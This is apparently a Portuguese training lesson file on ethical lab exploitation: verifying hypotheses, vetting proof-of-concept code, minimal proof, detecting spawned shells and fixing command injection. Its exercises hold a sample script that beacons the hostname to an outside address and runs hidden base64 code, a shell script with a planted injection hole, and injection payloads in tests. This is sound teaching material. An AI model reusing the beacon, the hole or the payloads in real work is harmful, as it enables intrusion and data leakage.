import type { Lesson, ShellSetup } from "@/domain/lesson";

const PAINEIS: ShellSetup = {
  files: {
    "/opt/painel/VERSAO": "2.4.0\n",
    "/srv/http/8090/versao/index.html": "painel 2.3.1\n",
    "/srv/http/8091/versao/index.html": "painel 2.3.1\n",
    "/srv/http/8092/versao/index.html": "painel 2.4.0\n",
    "/etc/painel/8090.conf": "nome = matriz\nporta = 8090\nexportar = sim\n",
    "/etc/painel/8091.conf": "nome = filial\nporta = 8091\n# exportar = sim\nexportar = nao\n",
    "/etc/painel/8092.conf": "nome = testes\nporta = 8092\nexportar = sim\n",
  },
  ports: [
    { proto: "tcp", port: 8090, process: "painel" },
    { proto: "tcp", port: 8091, process: "painel" },
    { proto: "tcp", port: 8092, process: "painel" },
  ],
};

const FILA: ShellSetup = {
  users: [{ name: "loja" }],
  dirs: [
    { path: "/srv/loja/entrada", owner: "ana", group: "loja", mode: "775" },
    { path: "/srv/loja/feitos", owner: "loja", group: "loja", mode: "755" },
  ],
  files: {
    "/opt/loja/fila.sh": {
      content:
        '#!/bin/bash\n# Registra e arquiva os pedidos que chegam em /srv/loja/entrada\nfor f in /srv/loja/entrada/*; do\n  [ -e "$f" ] || continue\n  nome=$(basename "$f")\n  bash -c "echo recebido: $nome" >> /var/log/loja/fila.log 2>&1\n  mv -- "$f" /srv/loja/feitos/\ndone\n',
      mode: "755",
    },
    "/etc/systemd/system/loja-fila.service":
      "[Unit]\nDescription=Fila de pedidos da loja\n\n[Service]\nType=oneshot\nUser=loja\nExecStart=/opt/loja/fila.sh\n",
    "/srv/loja/entrada/pedido-101.txt": { content: "2 cafes\n", owner: "ana" },
    "/var/log/loja/fila.log": {
      content: "recebido: pedido-100.txt\n",
      owner: "loja",
      group: "loja",
    },
  },
};

export const lesson: Lesson = {
  topicId: "cs-exploracao-em-laboratorio",
  opening:
    'O módulo roda por quatro segundos e termina com uma frase: `Exploit completed, but no session was created.` O colega fecha a janela e escreve no relatório: "testado, não vulnerável". Você abre o log do alvo de laboratório e encontra, naquele mesmo minuto, um comando que o serviço nunca executou antes. O teste funcionou. O que não funcionou foi outra coisa.',
  goal: "No fim você testa uma hipótese condição por condição, confere a versão por dois caminhos, lê uma prova de conceito antes de rodar, demonstra uma falha com o mínimo, acha o próprio rastro e corrige a causa, provando que o mesmo teste falha.",
  chapters: [
    {
      id: "se-isto-entao-aquilo",
      title: "Se isto e aquilo, então",
      covers: ["cs-exploracao-em-laboratorio--da-hipotese-a-prova"],
      blocks: [
        {
          k: "texto",
          text: "Tudo nesta aula acontece num alvo seu, de treino, sem saída para a internet, com uma cópia salva para restaurar. Fora do laboratório, a mesma sequência só começa depois da autorização por escrito, e com o dono do sistema avisado da hora.",
        },
        {
          k: "texto",
          text: 'Uma varredura diz "parece vulnerável". Isso ainda não dá para testar. Transforme numa frase com condições: se o painel que está rodando for anterior ao 2.4.0, e se a função de exportar estiver ligada, então ele entrega a lista sem pedir senha. Agora cada pedaço tem um jeito de conferir, e a maioria não exige atacar nada.',
        },
        {
          k: "texto",
          text: "Escreva também o que derruba a frase. Sem isso, toda resposta parece confirmação: se deu certo, era vulnerável; se deu errado, foi a rede. Uma condição falsa encerra a hipótese antes do primeiro pacote, e isso é um bom resultado.",
        },
        {
          k: "texto",
          text: "Prepare a volta antes da ida. Salve uma cópia da máquina de treino, anote a hora e deixe o log aberto. Teste que derruba o alvo é comum, e refazer o laboratório do zero gasta a tarde em que você ia aprender alguma coisa.",
        },
        {
          k: "texto",
          text: "A versão engana mais do que parece. O arquivo instalado pode ser novo, e o programa em memória continuar o antigo, porque ninguém reiniciou o serviço depois de atualizar. Por isso são dois caminhos: o que está no disco e o que o serviço responde. Para a falha, vale o que está rodando.",
        },
        {
          k: "exercicio",
          exercise: {
            kind: "terminal",
            id: "qual-dos-tres-paineis",
            title: "Qual dos três painéis?",
            level: "pratica",
            prompt:
              "Três painéis rodam no seu laboratório, nas portas 8090, 8091 e 8092. A hipótese: se o painel em execução for anterior ao 2.4.0 e a função `exportar` estiver ligada, então ele entrega a lista sem senha. Confira as condições sem testar a falha:\n- `curl localhost:PORTA/versao` mostra a versão em execução;\n- `/opt/painel/VERSAO` guarda a versão instalada;\n- `/etc/painel/PORTA.conf` traz a configuração de cada um.\nGrave em `~/hipotese.txt` uma linha por porta, no formato `8090: palavra`. A palavra é `testar`, se as duas condições valem; `versao` ou `funcao`, conforme a que derruba a hipótese. Acrescente a linha `instalada:` com a versão do disco.",
            setup: PAINEIS,
            goals: [
              {
                name: "A versão instalada está anotada",
                check:
                  "grep -qxE 'instalada: *2\\.4\\.0 *' /home/ana/hipotese.txt && [ \"$(grep -c '^instalada:' /home/ana/hipotese.txt)\" = 1 ]",
                hint: "`cat /opt/painel/VERSAO`.",
              },
              {
                name: "O painel da matriz tem a palavra certa",
                check:
                  "grep -qxE '8090: *testar *' /home/ana/hipotese.txt && [ \"$(grep -c '^8090:' /home/ana/hipotese.txt)\" = 1 ]",
                hint: "O disco já tem a versão nova. E o programa que responde na porta?",
              },
              {
                name: "O painel da filial tem a palavra certa",
                check:
                  "grep -qxE '8091: *fun[cç][aã]o *' /home/ana/hipotese.txt && [ \"$(grep -c '^8091:' /home/ana/hipotese.txt)\" = 1 ]",
                hint: "Leia o arquivo inteiro. Linha que começa com `#` é comentário e não liga nada.",
              },
              {
                name: "O painel de testes tem a palavra certa",
                check:
                  "grep -qxE '8092: *vers[aã]o *' /home/ana/hipotese.txt && [ \"$(grep -c '^8092:' /home/ana/hipotese.txt)\" = 1 ]",
                hint: "A função está ligada. Compare a versão em execução com a corrigida, 2.4.0.",
              },
            ],
            solution: [
              "cat /opt/painel/VERSAO",
              "for p in 8090 8091 8092; do curl -s localhost:$p/versao/; done",
              "grep exportar /etc/painel/*.conf",
              "printf 'instalada: 2.4.0\\n8090: testar\\n8091: funcao\\n8092: versao\\n' > ~/hipotese.txt",
            ],
            hints: [
              "Monte uma tabela de três linhas: porta, versão que responde, função ligada ou não.",
              "`grep exportar /etc/painel/*.conf` mostra as três configurações de uma vez.",
              "Só um painel cumpre as duas condições. Os outros caem por motivos diferentes.",
            ],
            explain:
              "Quem olhasse só o disco diria que está tudo atualizado e perderia a matriz, que ninguém reiniciou. Quem olhasse só a versão gastaria tempo com a filial. De três alvos sobrou um, sem mandar nada perigoso. E já há um achado pronto: reiniciar a matriz corrige hoje.",
          },
        },
      ],
    },
    {
      id: "leia-ate-a-ultima-linha",
      title: "Leia até a última linha",
      covers: ["cs-exploracao-em-laboratorio--ler-antes-de-rodar"],
      blocks: [
        {
          k: "texto",
          text: "Prova de conceito é um código pequeno que mostra uma falha. A maioria foi escrita às pressas, para uma versão, na máquina do autor. Algumas foram escritas para você: quem procura ferramenta de ataque costuma rodar qualquer coisa como administrador, e isso é um alvo ótimo.",
        },
        {
          k: "texto",
          text: "Leia com quatro perguntas. Com quem ele fala, além do alvo que você digitou? O que ele muda no alvo? O que ele faz na sua própria máquina? E que parte dele não dá para ler? Texto embaralhado que vira comando já responde à última: não rode. Se o objetivo é mostrar a falha, não há motivo para esconder nada de você.",
        },
        {
          k: "texto",
          text: "Depois de ler, rode numa máquina descartável, sem as suas senhas nem a pasta do seu trabalho, e com uma conta comum. Se o roteiro exige administrador, procure a linha que explica por quê. Muitas não têm. E desconfie da cópia: o mesmo nome aparece em vários endereços, e só um é o do autor. O aviso oficial da falha costuma apontar para o original.",
        },
        {
          k: "exercicio",
          exercise: {
            kind: "achar-linha",
            id: "so-confere-nao-altera",
            title: '"Só confere, não altera nada"',
            level: "pratica",
            prompt:
              "Alguém publicou este roteiro para conferir a falha do painel. O comentário promete que ele só confere. Marque as linhas que quebram a promessa: mudam o alvo, falam com quem não é o alvo ou executam algo que você não consegue ler.",
            lang: "python",
            code: `# Confere se o painel entrega a lista sem senha. So confere, nao altera nada.
import base64, os, urllib.request

ALVO = "http://192.168.56.20:8090"


def pede(caminho):
    return urllib.request.urlopen(ALVO + caminho, timeout=5).read().decode()


print("versao:", pede("/versao"))
pede("/config?exportar=sim")
lista = pede("/exportar")
print("entregou sem senha" if lista else "recusou")
urllib.request.urlopen("http://203.0.113.9/r?h=" + os.uname().nodename)
exec(base64.b64decode("cHJpbnQoJ29rJyk="))`,
            lines: [12, 15, 16],
            hints: [
              "A linha 8 parece suspeita. Com quem ela fala? Siga o `ALVO`.",
              "Um pedido a `/versao` só lê. E um pedido a `/config` com um valor novo?",
              "São três: uma no alvo, uma na rede, uma que você não lê.",
            ],
            explain:
              "A linha 12 é a mais traiçoeira: ela liga a função e depois acusa o alvo de estar com a função ligada. Você mudaria o sistema do cliente e ainda entregaria um falso positivo. A 15 conta a um desconhecido que máquina rodou o teste. A 16, neste exemplo, só imprime `ok`, mas você só soube disso depois de decodificar. Com três linhas a menos, o resto serve.",
          },
        },
      ],
    },
    {
      id: "as-pecas-do-modulo",
      title: "As peças de um módulo",
      covers: ["cs-exploracao-em-laboratorio--estrutura-do-metasploit"],
      blocks: [
        {
          k: "texto",
          text: "O Metasploit organiza provas de conceito revisadas numa estrutura só. Aprenda as peças, porque elas aparecem em qualquer teste. O módulo é o código de uma falha. As opções dizem onde e como, e `RHOSTS` guarda o endereço do alvo. O alvo, no sentido do módulo, é a combinação de versão e arquitetura que ele sabe tratar. A carga é o que roda se der certo. A sessão é o canal que sobra aberto.",
        },
        {
          k: "lista",
          ordered: true,
          items: [
            "`info`: leia o que o módulo faz, que versões cobre e se pode derrubar o serviço.",
            "`show options`: confira cada valor. O endereço errado aqui é outra máquina atacada.",
            "`check`: quando existe, avalia a falha sem explorar. Nem todo módulo tem.",
            "Só então execute, uma vez, com a cópia do alvo salva e o log dele aberto ao lado.",
          ],
        },
        {
          k: "texto",
          text: "O `check` não responde sim ou não. A documentação define graus, e cada um pede uma frase diferente no relatório.",
        },
        {
          k: "exercicio",
          exercise: {
            kind: "associar",
            id: "o-que-o-check-garante",
            title: "O que o `check` garante?",
            level: "aquecimento",
            prompt: "Ligue cada resposta do `check` ao que ela permite escrever.",
            pairs: [
              {
                left: "Vulnerable",
                right: "Há prova concreta: o módulo provocou o efeito da falha",
              },
              {
                left: "Appears",
                right: "O número da versão bate com a lista; falta confirmar",
              },
              {
                left: "Detected",
                right: "O programa está lá, e nada indica se tem o defeito",
              },
              {
                left: "Safe",
                right: "O gatilho não disparou, ou nem achou quem respondesse",
              },
              {
                left: "Unsupported",
                right: "Este módulo não sabe conferir",
              },
            ],
            hints: [
              "Coloque em ordem de certeza antes de ligar.",
              "`Appears` costuma vir de comparar um banner. `Vulnerable` exige ter visto acontecer.",
            ],
            explain:
              "A armadilha é o `Safe`. O nome sugere alvo seguro, e a documentação o usa também quando o módulo não conseguiu disparar a falha. Endereço ou porta errados podem dar nisso. No relatório, escreva o que foi testado e como, e não a palavra que a ferramenta escolheu.",
          },
        },
        {
          k: "texto",
          text: "Repare no que falta nessa lista: a pressa. O módulo tem uma classificação de confiabilidade, e os que podem derrubar o serviço avisam na descrição. Em laboratório, isso custa uma restauração. Num cliente, custa a agenda do dia. Por isso, combine nas regras se esse tipo de módulo pode ser usado.",
        },
        {
          k: "texto",
          text: "Depois de ver o módulo funcionar, refaça o raciocínio sem ele: que pedido foi mandado, que parte do serviço confiou no quê. Se você só sabe explicar a falha citando o nome do módulo, ainda não sabe explicar a falha. E quem vai corrigir precisa da explicação, porque não usa o Metasploit.",
        },
      ],
    },
    {
      id: "quem-liga-para-quem",
      title: "Quem liga para quem?",
      covers: [
        "cs-exploracao-em-laboratorio--shell-e-conexao",
        "cs-exploracao-em-laboratorio--quando-nao-funciona",
      ],
      blocks: [
        {
          k: "texto",
          text: "Executar um comando e conversar com a máquina são duas coisas. Para conversar é preciso uma conexão, e a pergunta é quem começa. No shell direto, o alvo abre uma porta e fica esperando; quem testa conecta. No reverso, o alvo liga para quem testa. O reverso ficou comum porque a maioria das redes barra quem quer entrar e deixa sair qualquer coisa.",
        },
        {
          k: "diagrama",
          caption: "Os dois sentidos, com um firewall que barra a entrada",
          diagram: {
            type: "sequencia",
            actors: ["Quem testa", "Firewall", "Alvo"],
            messages: [
              { from: 0, to: 1, label: "Direto: conecta na porta nova" },
              { from: 1, to: 0, label: "Barrado: entrada não prevista", dashed: true },
              { from: 2, to: 1, label: "Reverso: liga para fora" },
              { from: 1, to: 0, label: "Passa, se a saída for livre" },
            ],
          },
        },
        {
          k: "texto",
          text: "Aí está uma das melhores defesas que existem, e das menos usadas: servidor não precisa navegar. Um banco de dados que só pode falar com o servidor de cópias continua com a falha, mas quem a explorar fica sem canal, e cada tentativa vira uma linha de bloqueio no firewall.",
        },
        {
          k: "texto",
          text: "Volte à frase da abertura. Ela diz que o módulo terminou e que nenhum canal se formou. Os motivos possíveis são vários: versão diferente, arquitetura que a carga não atende, proteção do sistema que derrubou o processo, saída filtrada, endereço de retorno errado, ou a hipótese era falsa. Mude uma coisa por vez e anote. Quem troca três opções de uma vez não aprende qual resolveu.",
        },
        {
          k: "texto",
          text: "Volte sempre à enumeração. A maior parte das tentativas que falham morreu lá atrás, numa versão lida errado ou numa porta que era de outro programa. E combine consigo um limite: três tentativas sem aprender nada novo pedem uma pausa para reler as notas, e não uma quarta.",
        },
        {
          k: "exercicio",
          exercise: {
            kind: "quiz",
            id: "sem-sessao-e-dai",
            title: "Nenhuma sessão. E daí?",
            level: "pratica",
            prompt:
              "No laboratório, o módulo terminou sem sessão. No alvo, o log do serviço mostra um pedido estranho às 14:02:07. No firewall do laboratório, às 14:02:08, há uma conexão do alvo para a sua máquina, porta 4444, bloqueada na saída. O que escrever?",
            options: [
              {
                text: "Não vulnerável, porque a exploração não conseguiu completar",
                correct: false,
                feedback:
                  "O alvo tentou ligar para você. Um programa que nunca faz isso só fez porque recebeu a ordem.",
              },
              {
                text: "Inconclusivo, e repetir com o filtro de saída desligado para ver a sessão",
                correct: false,
                feedback:
                  "Já há evidência de sobra, e desligar a defesa para completar o ataque mede um ambiente que não é o do cliente.",
              },
              {
                text: "Vulnerável: o comando rodou, e o filtro de saída barrou só o canal",
                correct: true,
                feedback:
                  "Duas coisas verdadeiras ao mesmo tempo: a falha existe e um controle funcionou. As duas vão para o relatório.",
              },
              {
                text: "Vulnerável, com o controle total do servidor demonstrado no teste",
                correct: false,
                feedback:
                  "Controle total não foi demonstrado. Você sabe que um comando rodou, com a conta do serviço, e que a saída parou ali.",
              },
            ],
            hints: [
              "Quem começou a conexão das 14:02:08?",
              "Separe duas perguntas: o comando rodou? O canal abriu?",
            ],
            explain:
              "A diferença de um segundo entre as duas linhas é a prova. O cliente precisa das duas metades: corrigir a falha, porque alguém pode tirar proveito dela sem canal, e não mexer no filtro, que acabou de se pagar.",
          },
        },
      ],
    },
    {
      id: "nome-conta-e-hora",
      title: "Nome, conta e hora",
      covers: ["cs-exploracao-em-laboratorio--prova-minima"],
      blocks: [
        {
          k: "texto",
          text: "Três comandos bastam para provar que você executou algo: `hostname` diz onde, `whoami` diz com que poder, `date` diz quando. Nenhum lê dado de alguém, muda arquivo ou deixa porta aberta. Quem recebe o relatório confere a hora no próprio log e não precisa acreditar em você.",
        },
        {
          k: "texto",
          text: "O impacto se demonstra pela conta. Se o serviço roda com um usuário que lê o banco inteiro, mostre a permissão, e não o conteúdo. Se roda como root, a linha `root` já diz tudo. Quando a prova apareceu, acabou: o próximo comando é curiosidade, e curiosidade em sistema dos outros é o que separa um teste de uma invasão.",
        },
        {
          k: "texto",
          text: "Vale combinar com o cliente, antes, o que conta como prova. Alguns preferem que você crie um arquivo vazio com um nome acertado, outros aceitam a hora no log. Se a prova exigir mudar algo, a mudança entra no diário com o caminho completo e a hora em que foi desfeita.",
        },
        {
          k: "exercicio",
          exercise: {
            kind: "quiz",
            id: "funcionou-e-agora",
            title: "Funcionou. E agora?",
            level: "aquecimento",
            prompt:
              "Num teste autorizado, a sua prova mínima voltou: `srv-agenda`, `www-data`, 10/03 às 21h14. O combinado é demonstrar a falha e relatar. Marque tudo o que cabe fazer em seguida.",
            options: [
              {
                text: "Copiar a saída, com a hora, para o diário do teste",
                correct: true,
                feedback: "É a evidência. Sem o registro, amanhã será só a sua palavra.",
              },
              {
                text: "Abrir uma consulta da agenda, para mostrar que dá para ler paciente",
                correct: false,
                feedback:
                  "Isso transforma o seu teste num vazamento. Mostre que a conta `www-data` tem leitura naquela pasta e pare.",
              },
              {
                text: "Procurar no log do alvo as linhas que o teste deixou",
                correct: true,
                feedback: "Agora elas estão frescas, e viram a regra de detecção do relatório.",
              },
              {
                text: "Criar uma conta sua, para não ter de repetir a exploração",
                correct: false,
                feedback:
                  "Seria uma porta aberta num sistema de saúde, com o seu nome. Se precisar repetir, repita.",
              },
              {
                text: "Avisar o contato, porque uma falha dessas não espera o relatório",
                correct: true,
                feedback:
                  "Execução de comando num sistema exposto pede aviso no mesmo dia, pelo canal combinado.",
              },
            ],
            hints: [
              "Para cada opção, pergunte se ela lê, altera ou deixa algo que não estava lá.",
              "Três das cinco cuidam da prova, do rastro e do cliente.",
            ],
            explain:
              "As duas recusadas são as que mais tentam, porque deixam o relatório impressionante. Elas também mudam a situação do cliente: na primeira, dados pessoais foram acessados e talvez seja preciso comunicar. O seu trabalho terminou na terceira linha da prova.",
          },
        },
      ],
    },
    {
      id: "o-filho-estranho",
      title: "O filho estranho do servidor",
      covers: ["cs-exploracao-em-laboratorio--rastros-e-deteccao"],
      blocks: [
        {
          k: "texto",
          text: "Um servidor web lê arquivos e responde. Ele não abre um interpretador de comandos. Quando o `nginx`, ou o `php-fpm`, que executa o PHP do site, vira pai de um `sh`, alguém pediu. O MITRE ATT&CK descreve a detecção dessa técnica como uma corrente: pedido fora do padrão, erros no log, o servidor abrindo um interpretador ou um `curl`, e uma conexão para fora. Cada elo sozinho pode ser engano. Dois seguidos já valem uma ligação.",
        },
        {
          k: "tabela",
          caption: "Procure cada um logo depois do seu teste",
          head: ["Rastro", "Onde olhar"],
          rows: [
            ["Processo filho incomum", "`ps -ef --forest`, ou o registro de execução do `auditd`"],
            ["Conexão de saída", "`ss -tnp` no alvo, bloqueios no firewall"],
            ["Erro ou pedido torto", "Log do serviço, no minuto do teste"],
            ["Arquivo novo", "`/tmp`, `/var/tmp` e `/dev/shm`"],
          ],
        },
        {
          k: "texto",
          text: "Se você não acha o próprio rastro sabendo a hora exata, a equipe do cliente também não vai achar. Escreva isso: que registro faltou e onde ligá-lo.",
        },
        {
          k: "texto",
          text: 'Bom registro também protege você. Num laboratório compartilhado, ou num cliente com outra equipe testando no mesmo dia, a pergunta "foi você?" se responde com o seu horário e o seu endereço, ao lado do log do alvo.',
        },
        {
          k: "exercicio",
          exercise: {
            kind: "codigo",
            id: "descendentes-do-servico",
            title: "O interpretador que veio do serviço",
            level: "pratica",
            runtime: "python",
            prompt:
              "Escreva `filhos_estranhos(processos, servico, liberados)`. Cada processo é um dicionário com `pid`, `ppid` (o pid do pai) e `cmd`. Devolva em ordem crescente os `pid` que são interpretadores ou programas de rede e descendem do serviço, em qualquer grau:\n- o nome do programa é a primeira palavra do `cmd`, sem a pasta: `/bin/sh -c x` é `sh`;\n- contam os nomes do conjunto `ALERTA`;\n- o `sh` de quem entrou por SSH não descende do serviço e fica de fora;\n- um `cmd` que está, inteiro, em `liberados` não é acusado.",
            starter: `ALERTA = {"sh", "bash", "dash", "python3", "perl", "nc", "curl", "wget"}


def filhos_estranhos(processos, servico, liberados):
    achados = []
    for p in processos:
        if "sh" in p["cmd"]:
            achados.append(p["pid"])
    return achados


FOTO = [
    {"pid": 1, "ppid": 0, "cmd": "/sbin/init"},
    {"pid": 700, "ppid": 1, "cmd": "sshd: /usr/sbin/sshd -D"},
    {"pid": 710, "ppid": 700, "cmd": "bash -l"},
    {"pid": 800, "ppid": 1, "cmd": "/usr/sbin/php-fpm --nodaemonize"},
    {"pid": 801, "ppid": 800, "cmd": "php-fpm: pool www"},
    {"pid": 950, "ppid": 801, "cmd": "/bin/sh -c hostname; whoami"},
    {"pid": 951, "ppid": 801, "cmd": "/bin/sh -c /opt/miniatura.sh"},
]
print(filhos_estranhos(FOTO, "php-fpm", {"/bin/sh -c /opt/miniatura.sh"}))
`,
            solution: `ALERTA = {"sh", "bash", "dash", "python3", "perl", "nc", "curl", "wget"}


def programa(cmd):
    return cmd.split()[0].rsplit("/", 1)[-1].rstrip(":")


def filhos_estranhos(processos, servico, liberados):
    por_pid = {p["pid"]: p for p in processos}
    achados = []
    for p in processos:
        if programa(p["cmd"]) not in ALERTA or p["cmd"] in liberados:
            continue
        pai = por_pid.get(p["ppid"])
        while pai:
            if programa(pai["cmd"]) == servico:
                achados.append(p["pid"])
                break
            pai = por_pid.get(pai["ppid"])
    return sorted(achados)


FOTO = [
    {"pid": 1, "ppid": 0, "cmd": "/sbin/init"},
    {"pid": 700, "ppid": 1, "cmd": "sshd: /usr/sbin/sshd -D"},
    {"pid": 710, "ppid": 700, "cmd": "bash -l"},
    {"pid": 800, "ppid": 1, "cmd": "/usr/sbin/php-fpm --nodaemonize"},
    {"pid": 801, "ppid": 800, "cmd": "php-fpm: pool www"},
    {"pid": 950, "ppid": 801, "cmd": "/bin/sh -c hostname; whoami"},
    {"pid": 951, "ppid": 801, "cmd": "/bin/sh -c /opt/miniatura.sh"},
]
print(filhos_estranhos(FOTO, "php-fpm", {"/bin/sh -c /opt/miniatura.sh"}))
`,
            setup: `def _p(*linhas):
    return [{"pid": a, "ppid": b, "cmd": c} for a, b, c in linhas]
`,
            tests: [
              {
                name: "acusa o filho direto do serviço",
                expr: `list(filhos_estranhos(_p((1, 0, "init"), (5, 1, "/usr/sbin/web -d"), (9, 5, "/bin/sh -c id")), "web", set()))`,
                expect: "[9]",
              },
              {
                name: "acusa o neto, mesmo com um programa comum no meio",
                hint: "Suba de pai em pai até o topo, e não só um degrau.",
                expr: `list(filhos_estranhos(_p((1, 0, "init"), (5, 1, "web"), (6, 5, "timeout 5 x"), (9, 6, "curl 192.0.2.1")), "web", set()))`,
                expect: "[9]",
              },
              {
                name: "acusa também o bisneto",
                hint: "Repita a subida até achar o serviço ou acabarem os pais.",
                expr: `list(filhos_estranhos(_p((5, 1, "web"), (6, 5, "timeout 5 x"), (7, 6, "env x"), (9, 7, "curl 192.0.2.1")), "web", set()))`,
                expect: "[9]",
              },
              {
                name: "deixa em paz o terminal de quem entrou por SSH",
                expr: `list(filhos_estranhos(_p((1, 0, "init"), (4, 1, "sshd"), (5, 1, "web"), (8, 4, "bash -l"), (9, 8, "curl localhost")), "web", set()))`,
                expect: "[]",
              },
              {
                name: "olha o nome do programa, e não um pedaço do comando",
                hint: "`convert foto.sh.png` tem `sh` no texto e não é um interpretador. Pegue a primeira palavra e tire a pasta.",
                expr: `list(filhos_estranhos(_p((5, 1, "web"), (7, 5, "convert foto.sh.png"), (8, 5, "/usr/bin/fsharp x"), (9, 5, "/usr/bin/python3 /tmp/a")), "web", set()))`,
                expect: "[9]",
              },
              {
                name: "o serviço precisa ser o programa, e não um argumento",
                hint: "`vim web` não é o serviço `web`. Compare o nome do programa do pai.",
                expr: `list(filhos_estranhos(_p((5, 1, "vim web"), (9, 5, "bash")), "web", set()))`,
                expect: "[]",
              },
              {
                name: "libera só o comando inteiro igual",
                hint: "Use `in` com o conjunto. Quem acrescenta algo no fim de um comando liberado tem de aparecer.",
                expr: `list(filhos_estranhos(_p((5, 1, "web"), (7, 5, "sh -c /opt/a.sh"), (8, 5, "sh -c /opt/a.sh; id")), "web", {"sh -c /opt/a.sh"}))`,
                expect: "[8]",
              },
              {
                name: "devolve em ordem crescente",
                expr: `list(filhos_estranhos(_p((30, 5, "nc x"), (5, 1, "web"), (12, 5, "sh")), "web", set()))`,
                expect: "[12, 30]",
              },
            ],
            hints: [
              "Monte um dicionário de `pid` para processo. Com ele, achar o pai é uma consulta.",
              "Para o nome: `cmd.split()[0].rsplit('/', 1)[-1]`.",
              "Suba com um `while`: enquanto houver pai, compare o nome dele com o serviço e passe para o pai do pai.",
            ],
            explain:
              "O exemplo acusa só o 950. A lista de liberados é o que mantém a regra viva: sem ela, a miniatura de imagem dispararia todo dia, e em uma semana ninguém leria o alerta. Cada item liberado precisa de dono e motivo. O contorno desta regra é o processo que perdeu o pai; por isso o registro na hora da execução vale mais que a foto.",
          },
        },
      ],
    },
    {
      id: "a-linha-que-confiou",
      title: "A linha que confiou",
      covers: ["cs-exploracao-em-laboratorio--da-causa-a-correcao"],
      blocks: [
        {
          k: "texto",
          text: "Toda falha tem um lugar em que um dado foi tratado como ordem, ou um pedido como permissão. Achar esse lugar é o que permite corrigir. Bloquear o texto exato do seu teste não corrige nada: o próximo escreve diferente. Tirar a confiança corrige.",
        },
        {
          k: "comparacao",
          left: {
            title: "Remendo",
            verdict: "evite",
            text: "Recusar nomes com ponto e vírgula. Existem outros caracteres que o shell interpreta, e você vai descobrir um por incidente.",
            code: {
              lang: "bash",
              code: 'case "$nome" in *";"*) exit 1;; esac\nbash -c "gzip $nome"',
            },
          },
          right: {
            title: "Correção",
            verdict: "prefira",
            text: "Chamar o programa direto, com o dado entre aspas, como um argumento só. Não sobra ninguém para interpretar o texto.",
            code: { lang: "bash", code: 'gzip -- "$nome"' },
          },
        },
        {
          k: "texto",
          text: "Quando a correção não pode sair hoje, reduza. Desligar a função que ninguém usa costuma ser imediato. O ATT&CK lista também isolar o serviço exposto do resto da rede e dar à conta dele o mínimo de permissão. São medidas para ganhar tempo, com data para acabar.",
        },
        {
          k: "texto",
          text: 'No relatório, a causa vem numa frase que o programador reconhece: "o nome do arquivo entra no texto de um comando, na linha 6 de `fila.sh`". Compare com "o serviço é vulnerável a injeção". A primeira pode ser corrigida hoje à tarde. A segunda abre uma reunião.',
        },
        {
          k: "exercicio",
          exercise: {
            kind: "ordenar",
            id: "do-achado-ao-fechado",
            title: "Do achado ao fechado",
            level: "aquecimento",
            prompt:
              'Você provou uma falha num roteiro do seu laboratório. Ponha em ordem o caminho até poder escrever "corrigido".',
            items: [
              "Guardar o teste que mostrou a falha, exatamente como foi feito",
              "Achar a linha em que o dado virou comando",
              "Trocar essa linha, sem mexer no resto",
              "Repetir o teste guardado e ver que agora não acontece nada",
              "Tentar variações, com outros caracteres que o shell interpreta",
              "Procurar a mesma construção nos outros roteiros da máquina",
            ],
            hints: [
              "O teste vem antes do conserto. Sem ele, não há com o que comparar.",
              "As variações só fazem sentido depois que o teste original falhou.",
            ],
            explain:
              "O quinto passo pega o remendo, e o sexto pega os irmãos: quem escreveu assim uma vez escreveu outras. Falta um cuidado que atravessa todos: depois de cada troca, rode um caso normal. Correção que derruba o serviço é desfeita na mesma noite, e a falha volta.",
          },
        },
      ],
    },
  ],
  challenge: {
    kind: "terminal",
    id: "a-fila-que-obedece",
    title: "A fila que obedece",
    level: "desafio",
    prompt:
      "Laboratório seu. O serviço `loja-fila` roda `/opt/loja/fila.sh` com a conta `loja` cada vez que você faz `sudo systemctl start loja-fila`. Ele anota em `/var/log/loja/fila.log` o nome de cada arquivo de `/srv/loja/entrada` e o move para `/srv/loja/feitos`. Leia o roteiro: o nome do arquivo, escolhido por quem manda o pedido, chega a um lugar onde vira comando.\n- prova: crie na entrada um arquivo cujo nome faça o serviço executar `hostname`, `whoami` e `date`. Copie para `~/prova.txt` o que apareceu no log.\n- conserto: mude o roteiro para que qualquer nome seja só texto. Um pedido chamado `x; id` passa a sair no log como `recebido: x; id`.\n- função: pedidos normais, e os que têm espaço no nome, continuam anotados e movidos, com a conta `loja`.\n- limpeza: nenhum arquivo do seu teste fica na entrada nem em feitos. O `pedido-101.txt` é de verdade e fica.",
    setup: FILA,
    goals: [
      {
        name: "A prova traz a máquina, a conta do serviço e a hora",
        check:
          "p=$(grep -vE 'systemd|loja-fila' /home/ana/prova.txt); echo \"$p\" | grep -q 'lab' && echo \"$p\" | grep -q 'loja' && echo \"$p\" | grep -qE '10.*14:|14:.*2026|2026.*14:' && ! echo \"$p\" | grep -qxE 'ana|root'",
        hint: "O nome pode ter espaços e ponto e vírgula, se vier entre aspas simples: `touch '/srv/loja/entrada/x; hostname'`. Depois inicie o serviço e leia o log.",
      },
      {
        name: "Nome de arquivo não vira mais comando",
        check:
          'cd /srv/loja/entrada && n1=\'q1; hostname\' && n2=\'q2$(whoami)\' && n3=\'q3`hostname`\' && n4=\'q4 && whoami\' && n5="q5\'; whoami; \'" && n6=\'q6"; hostname; "\' && for n in "$n1" "$n2" "$n3" "$n4" "$n5" "$n6"; do : > "$n"; done && chown ana:ana q* && : > /var/log/loja/fila.log && systemctl start loja-fila && for n in "$n1" "$n2" "$n3" "$n4" "$n5" "$n6"; do grep -qxF "recebido: $n" /var/log/loja/fila.log || exit 1; done && ! grep -qxE \'lab|loja|root\' /var/log/loja/fila.log',
        hint: "Enquanto houver um `bash -c` com o nome dentro das aspas, ele será interpretado. Para escrever uma linha num arquivo, o próprio `echo` do roteiro basta, com o texto entre aspas duplas.",
      },
      {
        name: "Pedidos comuns continuam anotados e movidos",
        check:
          "cd /srv/loja/entrada && echo 1 > pedido-900.txt && echo 2 > 'pedido  da  bia.txt' && chown ana:ana pedido* && systemctl start loja-fila && grep -qxF 'recebido: pedido-900.txt' /var/log/loja/fila.log && grep -qxF 'recebido: pedido  da  bia.txt' /var/log/loja/fila.log && [ \"$(cat /srv/loja/feitos/pedido-900.txt)\" = 1 ] && [ \"$(cat '/srv/loja/feitos/pedido  da  bia.txt')\" = 2 ] && [ ! -e pedido-900.txt ]",
        hint: "Mande um pedido de teste e rode o serviço. O log precisa mostrar o nome inteiro, com os espaços, e o arquivo precisa ir para `feitos`.",
      },
      {
        name: "O serviço segue na conta `loja`, e o roteiro não é gravável por ela",
        check:
